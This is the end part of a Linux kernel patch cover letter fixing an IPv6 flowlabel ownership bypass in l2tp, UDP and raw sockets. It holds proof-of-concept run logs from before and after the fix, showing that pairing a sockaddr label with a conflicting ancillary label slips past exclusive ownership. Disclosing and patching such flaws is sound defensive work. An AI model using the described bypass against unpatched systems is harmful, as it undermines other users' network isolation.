TRIGGERED: sender-owned sockaddr label 0x11111 plus ancillary label 0x22222 bypassed exclusive ownership
=== [l2tp] exit=0 ===
=== waited 30s for lingering l2tp PoC flowlabels to expire ===
=== [udp] flowlabel-variant udp as test_user (no namespaces) ===
CapEff:	0000000000000000
Running as uid=1000 gid=1000 mode=udp
direct B ret=-1 errno=Invalid argument
cmsg-only B ret=-1 errno=Invalid argument
baseline A ret=4
baseline observed flowlabel 0x11111
sin6 A + cmsg B ret=4 errno=OK
bypass observed flowlabel 0x22222
=== [udp] exit=0 ===
=== [raw] flowlabel-variant raw as test_user; CAP_NET_RAW obtained via unshare -Urn (own user+net namespace, lo brought up inside) ===
outer: uid=1000(test_user) gid=1000(test_user) groups=1000(test_user)
CapEff:	0000000000000000
inner: uid=0(root) gid=0(root) groups=0(root)
CapEff:	000001ffffffffff
uid_map:          0       1000          1
Running as uid=0 gid=0 mode=raw
direct B ret=-1 errno=Invalid argument
cmsg-only B ret=-1 errno=Invalid argument
baseline A ret=4
baseline observed flowlabel 0x11111
sin6 A + cmsg B ret=4 errno=OK
bypass observed flowlabel 0x22222
=== [raw] exit=0 ===
[...]
-----END crash log-----

Post-fix (base-commit + patches 1-3):

----BEGIN crash log----
[...]
=== [l2tp] platform PoC as test_user (no namespaces) ===
CapEff:	0000000000000000
Running as uid=1000 gid=1000
direct exclusive-label send was rejected with EINVAL as expected
ancillary-only exclusive-label send was rejected with EINVAL as expected
baseline observed flowlabel 0x11111
bypass sendmsg: Invalid argument
=== [l2tp] exit=1 ===
=== waited 30s for lingering l2tp PoC flowlabels to expire ===
=== [udp] flowlabel-variant udp as test_user (no namespaces) ===
CapEff:	0000000000000000
Running as uid=1000 gid=1000 mode=udp
direct B ret=-1 errno=Invalid argument
cmsg-only B ret=-1 errno=Invalid argument
baseline A ret=4
baseline observed flowlabel 0x11111
sin6 A + cmsg B ret=-1 errno=Invalid argument
=== [udp] exit=0 ===
=== [raw] flowlabel-variant raw as test_user; CAP_NET_RAW obtained via unshare -Urn (own user+net namespace, lo brought up inside) ===
outer: uid=1000(test_user) gid=1000(test_user) groups=1000(test_user)
CapEff:	0000000000000000
inner: uid=0(root) gid=0(root) groups=0(root)
CapEff:	000001ffffffffff
uid_map:          0       1000          1
Running as uid=0 gid=0 mode=raw
direct B ret=-1 errno=Invalid argument
cmsg-only B ret=-1 errno=Invalid argument
baseline A ret=4
baseline observed flowlabel 0x11111
sin6 A + cmsg B ret=-1 errno=Invalid argument
=== [raw] exit=0 ===
[...]
-----END crash log-----

Best regards,
Ruide Cao

Ruide Cao (3):
  l2tp: revalidate IPv6 flowlabel after ancillary data
  ipv6: udp: revalidate flowlabel after ancillary data
  ipv6: raw: revalidate flowlabel after ancillary data

 net/ipv6/raw.c      | 5 +++++
 net/ipv6/udp.c      | 5 +++++
 net/l2tp/l2tp_ip6.c | 5 +++++
 3 files changed, 15 insertions(+)


base-commit: 6fa8b41044484c3c59a28b3b380613ccc0e69d40
-- 
2.47.3

